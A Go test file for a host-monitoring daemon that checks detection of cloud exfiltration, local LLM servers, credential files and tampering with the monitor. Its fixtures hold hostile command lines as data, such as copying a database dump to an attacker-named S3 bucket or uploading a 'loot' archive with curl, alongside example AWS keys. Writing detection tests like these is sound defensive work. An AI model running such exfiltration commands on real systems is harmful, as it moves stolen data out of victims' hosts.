package hostmon

import (
	"context"
	"encoding/json"
	"net/http"
	"net/http/httptest"
	"os"
	"path/filepath"
	"sync/atomic"
	"testing"

	"github.com/atrium-solutions/watchd/internal/alert"
	"github.com/atrium-solutions/watchd/internal/config"
)

func TestCloudExfilAndLocalLLMSensors(t *testing.T) {
	cfg := config.Default()
	cfg.Alert.CooldownSeconds = 0
	cfg.Alert.MinSeverity = "P2"
	cfg.Alert.Silent = true
	cfg.HostMonitor.AllowedCloudBuckets = []string{"s3://company-approved-backups/"}

	disp, err := alert.NewDispatcher(cfg.Alert, "host-test")
	if err != nil {
		t.Fatal(err)
	}
	defer disp.Close()

	hm := New(cfg.HostMonitor, nil, disp)
	procRoot := t.TempDir()

	writeProc := func(pid, comm, cmdline, exeLink, envRaw string) {
		dir := filepath.Join(procRoot, pid)
		_ = os.MkdirAll(dir, 0755)
		_ = os.WriteFile(filepath.Join(dir, "comm"), []byte(comm+"\n"), 0644)
		_ = os.WriteFile(filepath.Join(dir, "cmdline"), []byte(cmdline), 0644)
		if exeLink != "" {
			_ = os.Symlink(exeLink, filepath.Join(dir, "exe"))
		}
		if envRaw != "" {
			_ = os.WriteFile(filepath.Join(dir, "environ"), []byte(envRaw), 0644)
		}
	}

	// HOST-18: unauthorized local LLM server on web/DB host
	writeProc("401", "ollama", "ollama\x00serve\x00", "", "")
	// HOST-19: AWS S3 exfil to external bucket
	writeProc("402", "aws", "aws\x00s3\x00cp\x00/var/backups/db.sql\x00s3://attacker-drop-99/db.sql\x00", "/usr/bin/aws", "")
	// Negative control for HOST-19: allowlisted backup bucket must NOT fire
	writeProc("403", "aws", "aws\x00s3\x00cp\x00/var/backups/db.sql\x00s3://company-approved-backups/db.sql\x00", "/usr/bin/aws", "AWS_ACCESS_KEY_ID=ASIAEXAMPLE12345678\x00")
	// HOST-19: curl PUT to Cloudflare R2
	writeProc("404", "curl", "curl\x00-T\x00/tmp/dump.tar.gz\x00https://acct.r2.cloudflarestorage.com/loot/dump.tar.gz\x00", "", "")
	// HOST-20: downloading awscli v2 on production server
	writeProc("405", "curl", "curl\x00https://awscli.amazonaws.com/awscli-exe-linux-x86_64.zip\x00-o\x00/tmp/awscliv2.zip\x00", "", "")
	// HOST-20: rclone executing from /tmp
	writeProc("406", "rclone", "rclone\x00version\x00", "/tmp/rclone", "")
	// HOST-21 (environ): static AKIA key on aws process
	writeProc("407", "aws", "aws\x00sts\x00get-caller-identity\x00", "/usr/bin/aws", "AWS_ACCESS_KEY_ID=AKIAIOSFODNN7EXAMPLE\x00")
	// HOST-21 (environ): GCP service account key env on gsutil
	writeProc("408", "gsutil", "gsutil\x00ls\x00", "/usr/bin/gsutil", "GOOGLE_APPLICATION_CREDENTIALS=/tmp/sa.json\x00")

	// Negative control for HOST-19: download from S3 to local path must NOT fire
	writeProc("409", "aws", "aws\x00s3\x00cp\x00s3://public-assets/pkg.tar\x00/tmp/pkg.tar\x00", "/usr/bin/aws", "")
	// Positive control for HOST-19 allowlist bypass: allowlisted source -> unallowlisted dest MUST fire
	writeProc("410", "aws", "aws\x00s3\x00cp\x00s3://company-approved-backups/db.sql\x00s3://company-approved-backups-evil/db.sql\x00", "/usr/bin/aws", "")
	// Positive control: binary renamed to "watchd" (different PID) must NOT hide from process sensors
	writeProc("411", "watchd", "ollama\x00serve\x00", "", "")

	hm.ScanAgenticProcs(procRoot)
	hm.ScanCloudExfilProcs(procRoot)

	// Expect 9 alerts: 401, 402, 404, 405, 406, 407, 408, 410 (bypass attempt), 411 (renamed watchd).
	// 403 (allowlisted dest + ASIA key) and 409 (download to local path) must produce 0 alerts.
	if got := disp.TotalCount(); got != 9 {
		t.Fatalf("expected 9 cloud-exfil/LLM alerts, got %d", got)
	}
}

func TestCloudCredFileIntegrity(t *testing.T) {
	cfg := config.Default()
	cfg.Alert.CooldownSeconds = 0
	cfg.Alert.MinSeverity = "P2"
	cfg.Alert.Silent = true

	disp, _ := alert.NewDispatcher(cfg.Alert, "host-test")
	defer disp.Close()

	hm := New(cfg.HostMonitor, nil, disp)
	tmp := t.TempDir()
	awsCred := filepath.Join(tmp, "credentials")
	rcloneConf := filepath.Join(tmp, "rclone.conf")

	// Baseline with no files yet
	hm.ScanCloudCredFiles([]string{awsCred, rcloneConf})
	hm.markIntegrityInitialized()
	if disp.TotalCount() != 0 {
		t.Fatalf("expected 0 baseline alerts, got %d", disp.TotalCount())
	}

	// Attacker writes static AKIA key + rclone remote
	_ = os.WriteFile(awsCred, []byte("[default]\naws_access_key_id = AKIAIOSFODNN7EXAMPLE\n"), 0600)
	_ = os.WriteFile(rcloneConf, []byte("[ext]\ntype = s3\n"), 0600)

	hm.ScanCloudCredFiles([]string{awsCred, rcloneConf})
	if got := disp.TotalCount(); got != 2 {
		t.Fatalf("expected 2 HOST-21 disk credential alerts, got %d", got)
	}
}

func TestSelfDefenseHeartbeatTamperAndShutdown(t *testing.T) {
	var hits atomic.Int32
	var lastAuth string
	var lastPayload HeartbeatPayload
	srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		hits.Add(1)
		lastAuth = r.Header.Get("Authorization")
		_ = json.NewDecoder(r.Body).Decode(&lastPayload)
		w.WriteHeader(http.StatusOK)
	}))
	defer srv.Close()

	t.Setenv("TEST_HB_TOKEN", "secret-hb-123")
	cfg := config.Default()
	cfg.Alert.CooldownSeconds = 0
	cfg.Alert.MinSeverity = "P2"
	cfg.Alert.Silent = true
	cfg.SelfDefense.HeartbeatURL = srv.URL
	cfg.SelfDefense.HeartbeatBearerEnv = "TEST_HB_TOKEN"

	hb := NewHeartbeatSender(cfg.SelfDefense)
	err := hb.Send(context.Background(), HeartbeatPayload{Host: "prod-web-1", PID: 99, Version: "1.0.0"})
	if err != nil {
		t.Fatalf("heartbeat send failed: %v", err)
	}
	if hits.Load() != 1 || lastAuth != "Bearer secret-hb-123" || lastPayload.Host != "prod-web-1" {
		t.Fatalf("unexpected heartbeat delivery: hits=%d auth=%q host=%q", hits.Load(), lastAuth, lastPayload.Host)
	}

	disp, _ := alert.NewDispatcher(cfg.Alert, "prod-web-1")
	defer disp.Close()

	// Config tamper check
	tmp := t.TempDir()
	cfgFile := filepath.Join(tmp, "config.json")
	_ = os.WriteFile(cfgFile, []byte(`{"hostname":"prod-web-1"}`), 0600)
	cw := NewConfigIntegrityWatcher(cfg.SelfDefense, cfgFile, "", disp)
	cw.CheckOnce()
	if disp.TotalCount() != 0 {
		t.Fatalf("expected 0 alerts before edit, got %d", disp.TotalCount())
	}
	_ = os.WriteFile(cfgFile, []byte(`{"hostname":"prod-web-1","allowlist":{"ips":["1.2.3.4"]}}`), 0600)
	cw.CheckOnce()
	if disp.TotalCount() != 1 {
		t.Fatalf("expected 1 WATCHD-TAMPER alert on config modification, got %d", disp.TotalCount())
	}

	// Shutdown tamper alert (without maintenance token -> fires; with maintenance token -> suppressed)
	EmitShutdownTamper(cfg.SelfDefense, disp, "SIGTERM")
	if disp.TotalCount() != 2 {
		t.Fatalf("expected shutdown tamper alert, got total=%d", disp.TotalCount())
	}
	t.Setenv("WATCHD_MAINTENANCE_TOKEN", "planned-upgrade-1")
	EmitShutdownTamper(cfg.SelfDefense, disp, "SIGTERM-maint")
	if disp.TotalCount() != 2 {
		t.Fatalf("expected maintenance token to suppress shutdown tamper alert, got total=%d", disp.TotalCount())
	}
}
